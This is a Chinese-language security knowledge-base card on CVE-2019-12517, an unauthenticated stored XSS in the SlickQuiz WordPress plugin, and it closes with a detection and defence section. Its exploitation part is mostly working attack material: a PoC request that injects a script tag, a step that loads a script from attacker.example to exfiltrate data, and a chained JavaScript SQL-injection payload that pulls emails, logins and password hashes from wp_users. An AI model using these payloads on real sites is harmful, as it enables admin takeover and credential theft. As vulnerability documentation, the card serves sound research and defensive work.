---
id: web-generic-xss-wordpress-slickquiz-save-score-unauth-stored
title: SlickQuiz 分数保存接口未授权存储型 XSS：name/email/score 未转义回显，管理员查看即执行并可借会话拖凭据
type: scenario
domain: web
path: web/generic/xss
technique: wordpress-plugin-unauth-stored-xss-score-row
tags:
- web
- xss
- stored-xss
- wordpress
- plugin
- unauth
- cve-2019-12517
cve:
- CVE-2019-12517
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1267
  verified_at: '2026-12-14T19:31:52+08:00'
  notes: 已对照原文核对generate_score_row未转义、save_quiz_score未授权写入与链式XHR利用；原文仅在1.3.7.1上验证、未给受影响区间，affected_versions已clear；CVE-2019-12517与原文一致
url: /docs/web/generic/xss/web-generic-xss-wordpress-slickquiz-save-score-unauth-stored/
draft: false
kb_aliases:
- CVE-2019-12517
- SlickQuiz 存储型 XSS
- save_quiz_score XSS
- WordPress 插件未授权存储型 XSS
- 分数字段 XSS
---

## 一句话结论

SlickQuiz 插件的 `admin-ajax.php?action=save_quiz_score` 允许未认证用户写入分数记录，`generate_score_row()` 把 `name`/`email`/`score` 直接拼接进 HTML 表格且不转义，管理员打开 SlickQuiz 分数面板即触发存储型 XSS；脚本在 WordPress 后台源下执行，可借管理员会话同源发起请求，进一步利用插件中的认证后 SQL 注入拖走 `wp_users` 凭据。

## 原理

- 保存分数的 AJAX action 通过 `wp_ajax_nopriv_` 注册（未登录用户可调用），请求体 `json` 字段中的 `name`、`email`、`score` 完全由客户端控制。
- 后台渲染分数列表时，`php/slickquiz-scores.php` 的 `generate_score_row()` 直接做字符串拼接：`'<td class="table_name">' . $score->name . '</td>'`，没有 `esc_html()`/`esc_attr()`。数据来自数据库但输出未编码，属于典型的存储型 XSS。
- 「保存用户分数」选项开关只影响前端 UI 是否展示入口，不影响该接口写入与后台回显，因此默认关闭也不妨碍利用。
- 危害放大点：XSS 在 `/wp-admin/` 源下执行，可直接读取管理员可见的 nonce、以管理员身份调用后台接口；本例即用同源 `XMLHttpRequest`（`withCredentials = true`）请求存在 SQL 注入的 `admin.php?page=slickquiz-scores&id=...`，把 `wp_users` 的邮箱、登录名、密码哈希带出，形成未授权 → 管理员的完整接管链。

## 触发条件

- 目标 WordPress 安装并启用 SlickQuiz 插件（原文在 1.3.7.1 上验证；原文未给出明确的受影响版本区间）。
- 未认证用户可访问 `admin-ajax.php` 的 `save_quiz_score` action（插件默认行为）。
- 管理员（或任何能打开 SlickQuiz 分数面板的后台用户）访问分数列表页面。

## 利用步骤

1. 确认目标使用 SlickQuiz：前台测验页面/静态资源包含 `slickquiz`，后台路径 `/wp-admin/admin.php?page=slickquiz-scores`。
2. 未登录状态向 `admin-ajax.php` POST `action=save_quiz_score&json={...}`，在 `name`、`email`、`score` 任一字段注入 `<script>alert(1)</script>` 验证写入成功。
3. 诱导管理员打开 SlickQuiz 的 Scores 页面，脚本在后台源下执行。
4. 把 payload 换成外链脚本 `<script src='http://attacker.example/slickquiz.js'>`，脚本内用同源 XHR 调用后台 SQL 注入点拖 `wp_users`，再将结果外带。
5. 拿到 `user_email`、`user_login`、`user_pass` 后离线破解哈希或利用其他后台功能接管账号。

## PoC

最小写入请求（非原文 nonce，实际需取前台测验页下发的 nonce）：

```http
POST /wordpress/wp-admin/admin-ajax.php?_wpnonce=<前台nonce> HTTP/1.1
Host: victim.example
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest

action=save_quiz_score&json={"name":"xss<script>alert(1)</script>","email":"test@localhost","score":"1 / 1","quiz_id":1}
```

链式利用脚本（部署在攻击者服务器，由 XSS 引入后台执行）：

```js
let url = '/wordpress/wp-admin/admin.php?page=slickquiz-scores&id=';
let payload = '1337 UNION ALL SELECT NULL,CONCAT(IFNULL(CAST(user_email AS CHAR),0x20),0x3B,IFNULL(CAST(user_login AS CHAR),0x20),0x3B,IFNULL(CAST(user_pass AS CHAR),0x20)),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM wordpress.wp_users--';
let xhr = new XMLHttpRequest();
xhr.withCredentials = true;
xhr.onreadystatechange = function() {
  if (xhr.readyState === XMLHttpRequest.DONE) {
    let result = xhr.responseText.match(/(?:<h2>SlickQuiz Scores for ")(.*)(?:"<\/h2>)/);
    alert(result[1]);
  }
};
xhr.open('GET', url + payload, true);
xhr.send();
```

## 变体与关联

- 关联：[[web-generic-sqli-wordpress-slickquiz-get-quiz-by-id]]（同一插件的认证后 SQL 注入，本卡链式利用的第二步）。
- 变体：`name`/`email`/`score` 三个字段均可注入，任一即可；外链脚本、`<img onerror>`、事件属性等常规 XSS 载荷都适用。
- 变体：同模式可套用到任何「未认证写入 + 后台列表未转义回显」的插件功能（评分、留言、订单、日志表）。
- 边界：插件对输出做 `esc_html()`、对 AJAX 加 nonce/capability 校验，或管理员从不打开该页面时链条不成立。

## 检测与防御

- 检测：`save_quiz_score` 请求体中出现 HTML 标签；分数表 `name/email/score` 字段包含 `<script`/`onerror` 等特征；后台页面加载外部域脚本。
- 防御：输出一律 `esc_html()`/`esc_attr()` 转义；AJAX 接口加 nonce 与权限校验（非必要不开放 nopriv）；升级/移除 SlickQuiz 插件。
- 加固：后台启用 CSP 限制外部脚本；对管理员会话加 HttpOnly（降低凭据直接读取面，但无法阻止同源 XHR 操作）。
